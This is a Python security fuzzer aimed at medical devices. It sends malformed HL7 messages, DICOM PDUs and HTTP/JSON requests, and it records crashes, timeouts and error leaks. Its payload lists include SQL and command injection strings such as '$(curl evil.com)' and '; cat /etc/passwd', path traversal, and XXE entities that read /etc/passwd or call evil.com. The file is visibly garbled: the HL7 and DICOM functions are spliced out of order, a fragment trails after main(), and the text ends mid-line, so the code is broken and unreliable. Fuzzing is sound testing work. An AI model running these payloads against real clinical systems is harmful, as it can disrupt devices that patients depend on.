#!/usr/bin/env python3
"""
Medical Protocol Security Fuzzer
Tests HL7, DICOM, and HTTP API protocols for vulnerabilities
⚠️ FOR SECURITY TESTING ONLY
"""

import socket
import json
import random
import string
import time
from datetime import datetime
import requests
import warnings

warnings.filterwarnings('ignore', message='Unverified HTTPS request')
requests.packages.urllib3.disable_warnings()

class ProtocolFuzzer:
    def __init__(self, config_path="../config/security_config.json"):
        self.load_config(config_path)
        self.fuzzing_results = {
            'fuzzing_start_time': datetime.now().isoformat(),
            'hl7_fuzzing': [],
            'dicom_fuzzing': [],
            'http_api_fuzzing': [],
            'protocol_findings': []
        }
        
        # Initialize payload generators
        self.payloads = self._generate_payloads()
    
    def load_config(self, config_path):
        """Load configuration"""
        try:
            with open(config_path, 'r') as f:
                self.config = json.load(f)
        except FileNotFoundError:
            print(f"⚠️ Config file not found: {config_path}")
            self.config = {'scan_targets': {}}
    
    def _generate_payloads(self):
        """Generate fuzzing payloads for different attack vectors"""
        return {
            'buffer_overflow': [
                'A' * 100, 'A' * 1000, 'A' * 5000, 'A' * 10000,
                '\x00' * 100, '\xff' * 100, 'A' * 65535
            ],
            'format_string': [
                '%s%s%s%s', '%x%x%x%x', '%n%n%n%n',
                '%s%p%x%d.%s%p%x%d.%s%p%x%d.%s%p%x%d'
            ],
            'sql_injection': [
                "'; DROP TABLE patients; --",
                "' OR '1'='1' --",
                "' UNION SELECT * FROM users --",
                "'; INSERT INTO logs VALUES ('hacked'); --"
            ],
            'command_injection': [
                '; cat /etc/passwd',
                '| whoami',
                '`id`',
                '$(curl evil.com)',
                '; ping -c 3 127.0.0.1'
            ],
            'xml_injection': [
                "<?xml version='1.0'?><!DOCTYPE test [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><test>&xxe;</test>",
                "<?xml version='1.0'?><!DOCTYPE test [<!ENTITY xxe SYSTEM 'http://evil.com/'>]><test>&xxe;</test>"
            ],
            'unicode': [
                '\u0000', '\ufeff', '\u202e', '\u2028', '\u2029'
            ],
            'control_chars': [
                '\x00', '\x01', '\x02', '\x03', '\x04', '\x05',
                '\x7f', '\x80', '\x81', '\x82', '\x83'
            ]
        }
    
    def fuzz_hl7_protocol(self, target_ip, port=11112):
        """Fuzz HL7 protocol messages"""
        print(f"🏥 Fuzzing HL7 protocol on {target_ip}:{port}...")
        hl7_findings = []
        
        # Base HL7 message template
        base_hl7_message = (
            "MSH|^~\\&|SENDING_APP|SENDING_FACILITY|RECEIVING_APP|RECEIVING_FACILITY|"
            "20230101000000||ADT^A01|123456789|P|2.3\r"
            "PID|||PATIENT_ID||LAST^FIRST||19800101|M|||123 MAIN ST^^CITY^ST^12345\r"
        )
        
        # Test connection
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((target_ip, port))
            print(f"  ✅ Connected to DICOM service")
            
            # Test basic DICOM association
            try:
                sock.send(dicom_association_request)
                response = sock.recv(1024)
                print(f"  📨 DICOM service responded: {len(response)} bytes")
            except Exception as e:
                print(f"  ⚠️ Basic DICOM test failed: {e}")
            
            sock.close()
        except Exception as e:
            print(f"  ❌ Cannot connect to DICOM service: {e}")
            return dicom_findings
        
        # Fuzz DICOM PDU fields
        print(f"  🔍 Fuzzing DICOM PDU structures...")
        
        # Test malformed PDU lengths
        malformed_pdus = [
            # Oversized PDU length
            bytes([0x01, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF]) + b'A' * 100,
            # Zero PDU length
            bytes([0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]),
            # Invalid PDU type
            bytes([0xFF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10]) + b'A' * 16,
            # Buffer overflow attempt
            bytes([0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10, 0x00]) + b'A' * 10000
        ]
        
        for i, malformed_pdu in enumerate(malformed_pdus):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(5)
                sock.connect((target_ip, port))
                
                start_time = time.time()
                sock.send(malformed_pdu)
                
                try:
                    response = sock.recv(1024)
                    response_time = time.time() - start_time
                    
                    if response_time > 2:
                        dicom_findings.append({
                            'type': 'DICOM DoS Potential',
                            'severity': 'HIGH',
                            'pdu_type': f'Malformed PDU {i+1}',
                            'response_time': response_time,
                            'description': f'DICOM service slow response to malformed PDU'
                        })
                        print(f"    ⚠️ Slow response ({response_time:.2f}s) to malformed PDU {i+1}")
                
                except socket.timeout:
                    dicom_findings.append({
                        'type': 'DICOM Service Timeout',
                        'severity': 'HIGH',
                        'pdu_type': f'Malformed PDU {i+1}',
                        'description': 'DICOM service timeout with malformed PDU'
                    })
                    print(f"    ❌ Timeout with malformed PDU {i+1}")
                
                sock.close()
                time.sleep(0.1)
                
            except Exception as e:
                print(f"    ⚠️ DICOM fuzzing error: {e}")
        
        return dicom_findings
    
    def fuzz_http_api(self, target_ip, port):
        """Fuzz HTTP API endpoints"""
        print(f"🌐 Fuzzing HTTP API on {target_ip}:{port}...")
        api_findings = []
        
        protocol = "https" if port in [443, 8443, 8444, 8445] else "http"
        base_url = f"{protocol}://{target_ip}:{port}"
        
        # Common medical API endpoints to test
        api_endpoints = [
            '/api/patients', '/api/devices', '/api/vitals',
            '/api/reports', '/api/medications', '/api/alarms',
            '/api/config', '/api/status', '/api/logs'
        ]
        
        for endpoint in api_endpoints:
            print(f"  🔍 Fuzzing {endpoint}...")
            
            # Test different HTTP methods with payloads
            methods_to_test = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH']
            
            for method in methods_to_test:
                for payload_type, payloads in self.payloads.items():
                    for payload in payloads[:2]:  # Limit payloads
                        try:
                            # Prepare request data
                            url = f"{base_url}{endpoint}"
                            
                            if method == 'GET':
                                # Fuzz URL parameters
                                params = {'id': payload, 'filter': payload}
                                response = requests.get(url, params=params, timeout=5, verify=False)
                            
                            elif method in ['POST', 'PUT', 'PATCH']:
                                # Fuzz JSON body
                                json_data = {
                                    'patient_id': payload,
                                    'data': payload,
                                    'value': payload
                                }
                                response = requests.request(method, url, json=json_data, timeout=5, verify=False)
                            
                            elif method == 'DELETE':
                                # Fuzz delete endpoint
                                delete_url = f"{url}/{payload}"
                                response = requests.delete(delete_url, timeout=5, verify=False)
                            
                            # Analyze response
                            if response.status_code == 500:
                                api_findings.append({
                                    'type': 'HTTP 500 Error',
                                    'severity': 'MEDIUM',
                                    'endpoint': endpoint,
                                    'method': method,
                                    'payload_type': payload_type,
                                    'payload': str(payload)[:100],
                                    'description': f'Server error triggered by {payload_type} payload'
                                })
                                print(f"    ❌ 500 Error with {method} {payload_type}")
                            
                            # Check response time
                            if response.elapsed.total_seconds() > 3:
                                api_findings.append({
                                    'type': 'API DoS Potential',
                                    'severity': 'HIGH',
                                    'endpoint': endpoint,
                                    'method': method,
                                    'response_time': response.elapsed.total_seconds(),
                                    'description': f'API endpoint slow to respond: {response.elapsed.total_seconds():.2f}s'
                                })
                                print(f"    ⚠️ Slow API response ({response.elapsed.total_seconds():.2f}s)")
                            
                            # Check for error information disclosure
                            error_indicators = [
                                'stack trace', 'exception', 'sql error', 'database error',
                                'internal server error', 'debug', 'traceback'
                            ]
                            
                            response_text = response.text.lower()
                            for error_indicator in error_indicators:
                                if error_indicator in response_text:
                                    api_findings.append({
                                        'type': 'Error Information Disclosure',
                                        'severity': 'MEDIUM',
                                        'endpoint': endpoint,
                                        'method': method,
                                        'error_type': error_indicator,
                                        'description': f'API endpoint disclosed {error_indicator} information'
                                    })
                                    print(f"    ⚠️ Information disclosure: {error_indicator}")
                                    break
                            
                            time.sleep(0.1)  # Rate limiting
                            
                        except requests.exceptions.Timeout:
                            api_findings.append({
                                'type': 'API Timeout',
                                'severity': 'HIGH',
                                'endpoint': endpoint,
                                'method': method,
                                'payload_type': payload_type,
                                'description': f'API timeout with {payload_type} payload'
                            })
                            print(f"    ❌ Timeout with {method} {payload_type}")
                        
                        except requests.exceptions.ConnectionError:
                            api_findings.append({
                                'type': 'API Connection Error',
                                'severity': 'HIGH',
                                'endpoint': endpoint,
                                'method': method,
                                'description': f'API connection error - potential crash'
                            })
                            print(f"    ❌ Connection error with {method} - potential crash")
                            break  # Stop testing this endpoint if service crashed
                        
                        except Exception as e:
                            print(f"    ⚠️ API fuzzing error: {e}")
        
        return api_findings
    
    def fuzz_json_parsing(self, target_ip, port):
        """Test JSON parsing vulnerabilities"""
        print(f"📄 Fuzzing JSON parsing on {target_ip}:{port}...")
        json_findings = []
        
        protocol = "https" if port in [443, 8443, 8444, 8445] else "http"
        base_url = f"{protocol}://{target_ip}:{port}"
        
        # Malformed JSON payloads
        malicious_json_payloads = [
            # Deeply nested objects (DoS)
            '{"a":' + '{"b":' * 1000 + 'null' + '}' * 1000 + '}',
            # Large arrays
            '[' + '"test",' * 10000 + '"end"]',
            # Invalid JSON
            '{"invalid": json}',
            '{"missing_quote: "value"}',
            '{"trailing_comma": "value",}',
            # Unicode attacks
            '{"unicode": "\\u0000\\u0001\\u0002"}',
            # Injection attempts in JSON
            '{"patient_id": "; DROP TABLE patients; --"}',
            '{"command": "$(whoami)"}',
            # XXE in JSON
            '{"xml": "<?xml version=\\"1.0\\"?><!DOCTYPE test [<!ENTITY xxe SYSTEM \\"file:///etc/passwd\\">]><test>&xxe;</test>"}',
        ]
        
        json_endpoints = ['/api/patients', '/api/devices', '/api/update']
        
        for endpoint in json_endpoints:
            print(f"  🔍 Testing JSON parsing at {endpoint}...")
            
            for i, payload in enumerate(malicious_json_payloads):
                try:
                    headers = {'Content-Type': 'application/json'}
                    
                    start_time = time.time()
                    response = requests.post(
                        f"{base_url}{endpoint}",
                        data=payload,
                        headers=headers,
                        timeout=10,
                        verify=False
                    )
                    response_time = time.time() - start_time
                    
                    # Check for JSON parsing errors
                    if response.status_code == 400:
                        error_message = response.text.lower()
                        if 'json' in error_message or 'parse' in error_message:
                            json_findings.append({
                                'type': 'JSON Parsing Error Disclosure',
                                'severity': 'LOW',
                                'endpoint': endpoint,
                                'payload_index': i,
                                'description': 'JSON parsing error message disclosed'
                            })
                            print(f"    ⚠️ JSON error disclosure for payload {i}")
                    
                    # Check for DoS via slow parsing
                    if response_time > 5:
                        json_findings.append({
                            'type': 'JSON DoS via Slow Parsing',
                            'severity': 'HIGH',
                            'endpoint': endpoint,
                            'payload_index': i,
                            'response_time': response_time,
                            'description': f'JSON parsing took {response_time:.2f}s - potential DoS'
                        })
                        print(f"    ❌ Slow JSON parsing ({response_time:.2f}s) for payload {i}")
                    
                    time.sleep(0.1)
                    
                except requests.exceptions.Timeout:
                    json_findings.append({
                        'type': 'JSON Parsing Timeout',
                        'severity': 'HIGH',
                        'endpoint': endpoint,
                        'payload_index': i,
                        'description': 'JSON parsing caused timeout - potential DoS'
                    })
                    print(f"    ❌ JSON parsing timeout for payload {i}")
                
                except Exception as e:
                    print(f"    ⚠️ JSON fuzzing error: {e}")
        
        return json_findings
    
    def test_input_validation(self, target_ip, port):
        """Test input validation mechanisms"""
        print(f"✅ Testing input validation on {target_ip}:{port}...")
        validation_findings = []
        
        protocol = "https" if port in [443, 8443, 8444, 8445] else "http"
        base_url = f"{protocol}://{target_ip}:{port}"
        
        # Test different input validation bypasses
        validation_tests = [
            # Null byte injection
            {'param': 'file', 'value': 'config.txt\x00.jpg', 'attack': 'Null Byte Injection'},
            # Path traversal
            {'param': 'file', 'value': '../../../etc/passwd', 'attack': 'Path Traversal'},
            # Command injection
            {'param': 'ping', 'value': '127.0.0.1; cat /etc/passwd', 'attack': 'Command Injection'},
            # LDAP injection
            {'param': 'user', 'value': 'admin)(|(password=*))', 'attack': 'LDAP Injection'},
            # NoSQL injection
            {'param': 'user', 'value': '{"$ne": null}', 'attack': 'NoSQL Injection'},
        ]
        
        test_endpoints = ['/search', '/file', '/user', '/api/query']
        
        for endpoint in test_endpoints:
            for test in validation_tests:
                try:
                    params = {test['param']: test['value']}
                    response = requests.get(
                        f"{base_url}{endpoint}",
                        params=params,
                        timeout=5,
                        verify=False
                    )
                    
                    # Check if attack succeeded (no proper input validation)
                    success_indicators = [
                        'root:', '/bin/bash', 'uid=', 'gid=',  # Command injection success
                        'etc/passwd', 'config:', 'admin',     # File access success
                    ]
                    
                    response_text = response.text.lower()
                    for indicator in success_indicators:
                        if indicator in response_text:
                            validation_findings.append({
                                'type': 'Input Validation Bypass',
                                'severity': 'CRITICAL',
                                'endpoint': endpoint,
                                'attack_type': test['attack'],
                                'payload': test['value'],
                                'description': f'{test["attack"]} successful - input validation bypassed'
                            })
                            print(f"    ❌ {test['attack']} successful at {endpoint}")
                            break
                    
                    time.sleep(0.1)
                    
                except Exception as e:
                    print(f"    ⚠️ Input validation test error: {e}")
        
        return validation_findings
    
    def run_protocol_fuzzing(self, device_name, device_config):
        """Run complete protocol fuzzing tests"""
        print(f"\n🔧 Protocol Fuzzing: {device_name.upper()}")
        print("=" * 60)
        
        target_ip = device_config['ip']
        ports = device_config['ports']
        
        all_fuzzing_findings = []
        
        for port in ports:
            print(f"\n🔍 Fuzzing port {port}...")
            
            # HL7 fuzzing
            if port == 11112:
                hl7_findings = self.fuzz_hl7_protocol(target_ip, port)
                all_fuzzing_findings.extend(hl7_findings)
            
            # DICOM fuzzing
            elif port == 104:
                dicom_findings = self.fuzz_dicom_protocol(target_ip, port)
                all_fuzzing_findings.extend(dicom_findings)
            
            # HTTP API fuzzing
            elif port in [80, 8080, 8081, 8082, 443, 8443, 8444, 8445]:
                api_findings = self.fuzz_http_api(target_ip, port)
                all_fuzzing_findings.extend(api_findings)
                
                json_findings = self.fuzz_json_parsing(target_ip, port)
                all_fuzzing_findings.extend(json_findings)
                
                validation_findings = self.test_input_validation(target_ip, port)
                all_fuzzing_findings.extend(validation_findings)
        
        self.fuzzing_results['protocol_findings'].extend(all_fuzzing_findings)
        
        print(f"\n📊 Protocol Fuzzing Summary for {device_name}:")
        print(f"  Total Findings: {len(all_fuzzing_findings)}")
        critical = len([f for f in all_fuzzing_findings if f.get('severity') == 'CRITICAL'])
        high = len([f for f in all_fuzzing_findings if f.get('severity') == 'HIGH'])
        medium = len([f for f in all_fuzzing_findings if f.get('severity') == 'MEDIUM'])
        print(f"  🔴 Critical: {critical}")
        print(f"  🟡 High: {high}")
        print(f"  🟠 Medium: {medium}")
        
        return all_fuzzing_findings
    
    def generate_fuzzing_report(self, output_file=None):
        """Generate protocol fuzzing report"""
        if not output_file:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            output_file = f"../reports/protocol_fuzzing_{timestamp}.json"
        
        self.fuzzing_results['fuzzing_end_time'] = datetime.now().isoformat()
        
        # Calculate statistics
        total_findings = len(self.fuzzing_results['protocol_findings'])
        critical_findings = len([f for f in self.fuzzing_results['protocol_findings'] if f.get('severity') == 'CRITICAL'])
        high_findings = len([f for f in self.fuzzing_results['protocol_findings'] if f.get('severity') == 'HIGH'])
        medium_findings = len([f for f in self.fuzzing_results['protocol_findings'] if f.get('severity') == 'MEDIUM'])
        
        self.fuzzing_results['statistics'] = {
            'total_findings': total_findings,
            'critical_findings': critical_findings,
            'high_findings': high_findings,
            'medium_findings': medium_findings
        }
        
        # Save report
        try:
            with open(output_file, 'w') as f:
                json.dump(self.fuzzing_results, f, indent=2)
            print(f"\n📄 Protocol fuzzing report saved to: {output_file}")
        except Exception as e:
            print(f"❌ Error saving report: {e}")
        
        # Print summary
        print(f"\n📊 PROTOCOL FUZZING REPORT")
        print("=" * 40)
        print(f"Total Protocol Findings: {total_findings}")
        print(f"🔴 Critical Issues: {critical_findings}")
        print(f"🟡 High Issues: {high_findings}")
        print(f"🟠 Medium Issues: {medium_findings}")
        
        if critical_findings > 0:
            print("\n⚠️ CRITICAL PROTOCOL VULNERABILITIES FOUND!")
        
        return output_file

def main():
    """Main execution function"""
    print("🔧 Medical Protocol Security Fuzzer")
    print("=" * 50)
    
    fuzzer = ProtocolFuzzer()
    
    # Load targets from config
    for device_name, device_config in fuzzer.config.get('scan_targets', {}).items():
        fuzzer.run_protocol_fuzzing(device_name, device_config)
    
    report_file = fuzzer.generate_fuzzing_report()
    print(f"\nProtocol fuzzing complete! Check {report_file} for detailed results.")

if __name__ == "__main__":
    main()out(10)
            sock.connect((target_ip, port))
            print(f"  ✅ Connected to HL7 service")
            
            # Test basic HL7 message
            try:
                sock.send(base_hl7_message.encode())
                response = sock.recv(1024)
                print(f"  📨 HL7 service responded: {len(response)} bytes")
            except Exception as e:
                print(f"  ⚠️ Basic HL7 test failed: {e}")
            
            sock.close()
        except Exception as e:
            print(f"  ❌ Cannot connect to HL7 service: {e}")
            return hl7_findings
        
        # Fuzz different HL7 fields
        hl7_fields_to_fuzz = [
            ('Sending Application', 3),
            ('Patient ID', 3),
            ('Patient Name', 5),
            ('Message Control ID', 9)
        ]
        
        for field_name, field_index, in hl7_fields_to_fuzz:
            print(f"  🔍 Fuzzing {field_name} field...")
            
            for payload_type, payloads in self.payloads.items():
                for payload in payloads[:3]:  # Limit payloads to avoid overwhelming
                    try:
                        # Create malicious HL7 message
                        hl7_parts = base_hl7_message.split('|')
                        if field_index < len(hl7_parts):
                            hl7_parts[field_index] = payload
                            malicious_hl7 = '|'.join(hl7_parts)
                            
                            # Send malicious message
                            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            sock.settimeout(5)
                            sock.connect((target_ip, port))
                            
                            start_time = time.time()
                            sock.send(malicious_hl7.encode())
                            
                            try:
                                response = sock.recv(1024)
                                response_time = time.time() - start_time
                                
                                # Check for suspicious responses
                                if b'error' in response.lower() or b'exception' in response.lower():
                                    hl7_findings.append({
                                        'type': 'HL7 Error Response',
                                        'severity': 'MEDIUM',
                                        'field': field_name,
                                        'payload_type': payload_type,
                                        'payload': payload[:100],  # Truncate for readability
                                        'response': response.decode('utf-8', errors='ignore')[:200],
                                        'description': f'HL7 service returned error for malformed {field_name}'
                                    })
                                    print(f"    ❌ Error response for {payload_type} in {field_name}")
                                
                                # Check for long response times (potential DoS)
                                if response_time > 3:
                                    hl7_findings.append({
                                        'type': 'HL7 DoS Potential',
                                        'severity': 'HIGH',
                                        'field': field_name,
                                        'payload_type': payload_type,
                                        'response_time': response_time,
                                        'description': f'HL7 service took {response_time:.2f}s to respond'
                                    })
                                    print(f"    ⚠️ Slow response ({response_time:.2f}s) for {payload_type}")
                                    
                            except socket.timeout:
                                hl7_findings.append({
                                    'type': 'HL7 Timeout',
                                    'severity': 'HIGH',
                                    'field': field_name,
                                    'payload_type': payload_type,
                                    'description': f'HL7 service timeout with {payload_type} payload'
                                })
                                print(f"    ❌ Timeout for {payload_type} in {field_name}")
                            
                            sock.close()
                            time.sleep(0.1)  # Brief delay between tests
                            
                    except Exception as e:
                        print(f"    ⚠️ Fuzzing error: {e}")
        
        return hl7_findings
    
    def fuzz_dicom_protocol(self, target_ip, port=104):
        """Fuzz DICOM protocol messages"""
        print(f"🏥 Fuzzing DICOM protocol on {target_ip}:{port}...")
        dicom_findings = []
        
        # Basic DICOM association request
        dicom_association_request = bytes([
            0x01, 0x00, 0x00, 0x00,  # PDU Type and Reserved
            0x00, 0x00, 0x00, 0x40,  # PDU Length (64 bytes)
            0x00, 0x01,              # Protocol Version
            0x00, 0x00,              # Reserved
            # Called AE Title (16 bytes)
            *b'MEDICAL_DEVICE   ',
            # Calling AE Title (16 bytes) 
            *b'SECURITY_TESTER ',
            # Variable length fields would follow...
            *([0x00] * 32)           # Padding for basic test
        ])
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settime
